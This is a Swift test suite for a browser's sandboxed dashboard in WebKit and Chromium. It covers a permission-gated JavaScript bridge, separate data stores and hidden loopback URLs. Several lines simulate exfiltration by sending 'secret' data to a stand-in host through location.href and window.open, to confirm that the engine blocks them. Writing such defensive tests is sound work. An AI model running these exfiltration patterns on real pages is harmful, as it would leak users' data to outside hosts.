import Foundation
import GargantuaCore
import GargantuaDashboard
import Testing
@testable import GargantuaEngine

@MainActor
private final class EchoDashboardAPIHandler: DashboardAPIHandling {
    private(set) var contexts: [DashboardAPICallContext] = []

    func handleDashboardCall(
        _ call: DashboardAPICall,
        context: DashboardAPICallContext
    ) async throws -> JSONValue {
        contexts.append(context)
        return call.arguments
    }
}

@Suite("Engine-neutral dashboard rendering")
@MainActor
struct DashboardEngineIntegrationTests {
    @Test("WebKit renders loopback dashboard assets while publishing only the logical URL")
    func webKitDashboardBridge() async throws {
        let fixture = try makeFixture()
        defer { try? FileManager.default.removeItem(at: fixture.root) }
        let broker = DashboardAssetBroker(
            profileID: fixture.profileID,
            root: fixture.root
        )
        let transport = try await broker.start()
        defer { Task { await broker.stop() } }

        let dashboardConfiguration = try #require(EngineDashboardConfiguration(
            dashboardID: fixture.dashboardID,
            profileID: fixture.profileID,
            assetRevision: fixture.assetRevision,
            logicalBaseURL: transport.logicalBaseURL,
            transportBaseURL: transport.transportBaseURL
        ))
        let adapter = WebKitEngineAdapter()
        let session = try await adapter.makeSession(configuration: .init(
            tabID: fixture.tabID,
            profileID: fixture.profileID,
            isEphemeral: false,
            storageRoot: fixture.root,
            proxy: .init(port: 9, bearerToken: "dashboard-must-bypass-this-proxy"),
            dashboard: dashboardConfiguration
        ))
        defer { Task { await session.close() } }
        let ordinarySession = try await adapter.makeSession(configuration: .init(
            tabID: TabID(),
            profileID: fixture.profileID,
            isEphemeral: false,
            storageRoot: fixture.root,
            proxy: .init(port: 9, bearerToken: "dashboard-must-bypass-this-proxy")
        ))
        let dashboardWebKit = try #require(session as? WebKitEngineSession)
        let ordinaryWebKit = try #require(ordinarySession as? WebKitEngineSession)
        #expect(dashboardWebKit.webView.configuration.websiteDataStore !==
            ordinaryWebKit.webView.configuration.websiteDataStore)
        await ordinarySession.close()
        let dashboardSession = try #require(session as? any DashboardAPIEngineSession)
        let handler = EchoDashboardAPIHandler()
        dashboardSession.dashboardAPIHandler = handler
        dashboardSession.isDashboardAPIEnabled = false
        var finishedURL: URL?
        session.eventHandler = { event in
            if case let .navigationFinished(navigation, _) = event {
                finishedURL = navigation.url
            }
        }

        try await session.navigate(.init(url: transport.logicalEntryURL, historyPolicy: .suppress))
        #expect(try await waitForJavaScriptString("globalThis.__inlineDashboardScript", in: session) == "ok")
        let denied = try await waitForJavaScriptString("globalThis.__dashboardResult", in: session)
        #expect(denied != "ok")
        #expect(handler.contexts.isEmpty)
        dashboardSession.isDashboardAPIEnabled = true
        _ = try await session.evaluateJavaScript(#"globalThis.__dashboardResult = 'pending'; globalThis.gargantua.call('echo', { value: 'ok' }).then(value => { globalThis.__dashboardResult = value.value; }).catch(error => { globalThis.__dashboardResult = String(error); }); true"#)
        let result = try await waitForJavaScriptString("globalThis.__dashboardResult", in: session)
        #expect(result == "ok")
        #expect(finishedURL == transport.logicalEntryURL)
        let physicalLocation = try await session.evaluateJavaScript("location.href")
        guard case let .string(location) = physicalLocation else {
            Issue.record("Expected a physical document location")
            return
        }
        #expect(location.hasPrefix(transport.transportBaseURL.absoluteString))
        #expect(!finishedURL!.absoluteString.contains("127.0.0.1"))
        let context = try #require(handler.contexts.last)
        #expect(context.tabID == fixture.tabID)
        #expect(context.sessionID == session.sessionID)
        #expect(context.profileID == fixture.profileID)
        #expect(context.dashboardID == fixture.dashboardID)
        #expect(context.assetRevision == fixture.assetRevision)
        try await verifyDashboardCannotNavigateOrOpenExternally(
            session,
            expectedPhysicalPrefix: transport.transportBaseURL.absoluteString
        )

        await session.close()
        await broker.stop()
    }

    @Test("Chromium renders the same dashboard and exposes the same permission API contract")
    func chromiumDashboardBridge() async throws {
        let adapter = ChromiumEngineAdapter()
        guard adapter.isAvailable else { return }
        let fixture = try makeFixture()
        defer { try? FileManager.default.removeItem(at: fixture.root) }
        let broker = DashboardAssetBroker(
            profileID: fixture.profileID,
            root: fixture.root
        )
        let transport = try await broker.start()
        defer { Task { await broker.stop() } }
        let dashboardConfiguration = try #require(EngineDashboardConfiguration(
            dashboardID: fixture.dashboardID,
            profileID: fixture.profileID,
            assetRevision: fixture.assetRevision,
            logicalBaseURL: transport.logicalBaseURL,
            transportBaseURL: transport.transportBaseURL
        ))
        let session = try await adapter.makeSession(configuration: .init(
            tabID: fixture.tabID,
            profileID: fixture.profileID,
            isEphemeral: false,
            storageRoot: fixture.root,
            proxy: .init(port: 9, bearerToken: "dashboard-must-bypass-this-proxy"),
            dashboard: dashboardConfiguration
        ))
        defer { Task { await session.close() } }
        let dashboardSession = try #require(session as? any DashboardAPIEngineSession)
        let handler = EchoDashboardAPIHandler()
        dashboardSession.dashboardAPIHandler = handler
        dashboardSession.isDashboardAPIEnabled = false
        var finishedURL: URL?
        session.eventHandler = { event in
            if case let .navigationFinished(navigation, _) = event {
                finishedURL = navigation.url
            }
        }

        try await session.navigate(.init(url: transport.logicalEntryURL, historyPolicy: .suppress))
        #expect(try await waitForJavaScriptString("globalThis.__inlineDashboardScript", in: session) == "ok")
        let denied = try await waitForJavaScriptString("globalThis.__dashboardResult", in: session)
        #expect(denied != "ok")
        #expect(handler.contexts.isEmpty)
        dashboardSession.isDashboardAPIEnabled = true
        _ = try await session.evaluateJavaScript(#"globalThis.__dashboardResult = 'pending'; globalThis.gargantua.call('echo', { value: 'ok' }).then(value => { globalThis.__dashboardResult = value.value; }).catch(error => { globalThis.__dashboardResult = String(error); }); true"#)
        let result = try await waitForJavaScriptString("globalThis.__dashboardResult", in: session)
        #expect(result == "ok")
        #expect(finishedURL == transport.logicalEntryURL)
        #expect(!finishedURL!.absoluteString.contains("127.0.0.1"))
        let context = try #require(handler.contexts.last)
        #expect(context.sessionID == session.sessionID)
        #expect(context.profileID == fixture.profileID)
        #expect(context.dashboardID == fixture.dashboardID)
        #expect(context.assetRevision == fixture.assetRevision)
        let screenshot = try await session.snapshot()
        #expect(screenshot.mediaType == "image/png")
        #expect(!screenshot.data.isEmpty)
        let nativeSurface = try #require(session as? any MacEngineSurfaceProviding)
        #expect(nativeSurface.nativeView != nil)
        try await verifyDashboardCannotNavigateOrOpenExternally(
            session,
            expectedPhysicalPrefix: transport.transportBaseURL.absoluteString
        )

        await session.close()
        await adapter.shutdownAll()
        let durableHistory = fixture.root
            .appendingPathComponent("Chromium", isDirectory: true)
            .appendingPathComponent(fixture.profileID.description, isDirectory: true)
            .appendingPathComponent("Default", isDirectory: true)
            .appendingPathComponent("History")
        #expect(!FileManager.default.fileExists(atPath: durableHistory.path))
        await broker.stop()
    }

    private func verifyDashboardCannotNavigateOrOpenExternally(
        _ session: any RenderingEngineSession,
        expectedPhysicalPrefix: String
    ) async throws {
        _ = try await session.evaluateJavaScript(
            "location.href = 'https://dashboard-exfiltration.invalid/?data=secret'; true"
        )
        var recoveredLocation: String?
        for _ in 0..<100 {
            if case let .string(value) = try await session.evaluateJavaScript("location.href"),
               value.hasPrefix(expectedPhysicalPrefix) {
                recoveredLocation = value
                break
            }
            try await Task.sleep(for: .milliseconds(25))
        }
        #expect(recoveredLocation?.hasPrefix(expectedPhysicalPrefix) == true)
        let popup = try await session.evaluateJavaScript(
            "window.open('https://dashboard-exfiltration.invalid/?data=secret') === null"
        )
        #expect(popup == .bool(true))
    }

    private func waitForJavaScriptString(
        _ expression: String,
        in session: any RenderingEngineSession
    ) async throws -> String {
        for _ in 0..<100 {
            if case let .string(value) = try await session.evaluateJavaScript(expression),
               value != "pending" {
                return value
            }
            try await Task.sleep(for: .milliseconds(25))
        }
        throw RenderingEngineError.launchFailed("Dashboard JavaScript did not finish")
    }

    private func waitForJavaScriptBoolean(
        _ expression: String,
        in session: any RenderingEngineSession
    ) async throws -> Bool {
        for _ in 0..<100 {
            if case .bool(true) = try await session.evaluateJavaScript(expression) { return true }
            try await Task.sleep(for: .milliseconds(25))
        }
        return false
    }

    private func makeFixture() throws -> (
        root: URL,
        profileID: ProfileID,
        dashboardID: DashboardID,
        tabID: TabID,
        assetRevision: String
    ) {
        let root = FileManager.default.temporaryDirectory
            .appendingPathComponent("GargantuaEngineDashboard-\(UUID().uuidString)", isDirectory: true)
        try FileManager.default.createDirectory(at: root, withIntermediateDirectories: true)
        try Data(#"<!doctype html><html><head><script>globalThis.__inlineDashboardScript = 'ok';</script><script src="dashboard.js"></script></head><body>Dashboard<button id="interactive" style="position:fixed;left:20px;top:100px;width:160px;height:50px">Click</button></body></html>"#.utf8)
            .write(to: root.appendingPathComponent("index.html"))
        try Data(#"globalThis.__dashboardResult = 'pending'; globalThis.gargantua.call('echo', { value: 'ok' }).then(value => { globalThis.__dashboardResult = value.value; }).catch(error => { globalThis.__dashboardResult = String(error); }); addEventListener('DOMContentLoaded', () => document.querySelector('#interactive').addEventListener('click', () => { globalThis.__dashboardClicked = true; globalThis.__gesturePopupBlocked = window.open('https://dashboard-exfiltration.invalid/?gesture=secret') === null; }));"#.utf8)
            .write(to: root.appendingPathComponent("dashboard.js"))
        return (root, ProfileID(), DashboardID(), TabID(), "revision-test")
    }
}
